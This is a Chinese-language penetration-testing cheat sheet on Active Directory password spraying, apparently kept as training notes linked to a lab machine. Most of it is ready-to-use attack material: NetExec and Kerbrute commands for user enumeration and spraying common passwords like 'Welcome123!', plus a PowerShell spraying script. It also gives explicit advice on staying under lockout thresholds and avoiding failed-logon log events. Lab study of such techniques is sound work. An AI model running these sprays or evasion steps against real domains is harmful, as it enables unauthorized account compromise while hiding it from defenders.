# 💥 Active Directory 網域密碼噴灑攻擊 (ad-password-spraying)

本文件說明在 Active Directory 網域環境中，如何透過列舉密碼政策、規避帳戶鎖定閾值，並使用 NetExec、PowerShell 或 Kerbrute 進行單一密碼橫向噴灑與帳號枚舉的技巧。

---

## 🔍 漏洞成因與原理

傳統暴力破解（針對單一帳戶嘗試大量密碼）極易觸發 Windows Active Directory 的「帳戶鎖定閾值 (Account Lockout Threshold)」，導致目標帳號被鎖定並引起監控告警。

**密碼噴灑 (Password Spraying)** 採取反向策略：
1. 先查詢網域的密碼政策（確認密碼最小長度、複雜度需求，以及最關鍵的**帳戶鎖定閾值**與**重設鎖定計數時間**）。
2. 收集網域內所有有效使用者名稱列表。
3. 選定一個極高機率被使用的常用密碼（如季節密碼 `Fall2023!`、公司名稱、`Welcome1` 等），對整個網域的使用者名單進行「單次、低頻率」嘗試。
4. 只要有任一使用者採用該弱密碼，即可在不鎖定任何帳號的情況下獲得初始網域立足點。

---

## 🛠️ 常見利用與繞過技巧

### 1. 查詢網域密碼政策
在進行任何密碼攻擊前，**必須先確認帳戶鎖定規則**：
```cmd
:: 使用 Windows 內建命令查詢
net accounts /domain
```
```powershell
# 使用 PowerView 查詢
(Get-DomainPolicy)."System Access"
```
重點關注：
- `Lockout threshold`（鎖定閾值：0 代表不鎖定；若有數值，每次噴灑嘗試次數不可超過此值）
- `Lockout observation window (mins)`（重設鎖定計數器的時間間隔）
- `Minimum password length`（密碼最小長度）

### 2. 使用 NetExec (nxc) 進行噴灑
NetExec (前身為 CrackMapExec) 支援 SMB 與 Kerberos 協議進行密碼驗證：
```bash
# 1. 透過 SMB 協議嘗試單一密碼噴灑
nxc smb <DC_IP> -u user.txt -p 'Welcome123!' --continue-on-success

# 2. 透過 Kerberos 協議進行噴灑 (速度快且不易留下 SMB 登入事件日誌)
nxc kerberos <DC_IP> -u user.txt -p 'Welcome123!'
```

### 3. 使用 Kerbrute 進行快速列舉與噴灑
[Kerbrute](https://github.com/ropnop/kerbrute) 利用 Kerberos Pre-Authentication 發送 TGT 請求，速度極快且不會在安全日誌中留下 4625 (Logon Failure) 事件：
```bash
# 1. 使用者名稱枚舉 (User Enumeration)
./kerbrute_windows_amd64.exe userenum -d <domain.com> --dc <DC_IP> users_wordlist.txt

# 2. 密碼噴灑 (Password Spraying)
./kerbrute_windows_amd64.exe passwordspray -d <domain.com> --dc <DC_IP> valid_users.txt 'Summer2023!'
```

### 4. PowerShell 自建密碼噴灑腳本
在目標 Windows 終端無外部工具時，可利用 .NET `PrincipalContext` 物件驗證：
```powershell
$users = Get-Content .\users.txt
$password = "Welcome123!"

foreach ($user in $users) {
    $domain = "corp.com"
    $context = New-Object System.DirectoryServices.AccountManagement.PrincipalContext([System.DirectoryServices.AccountManagement.ContextType]::Domain, $domain)
    $valid = $context.ValidateCredentials($user, $password)
    if ($valid) {
        Write-Host "[+] 成功命中: $user : $password" -ForegroundColor Green
    }
}
```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[Windows Active Directory 驗證]]（在資訊收集確認網域密碼鎖定政策後，使用已知弱密碼透過 `nxc` 與 `kerbrute` 對有效使用者名單進行密碼噴灑，成功取得初始成員權限）。
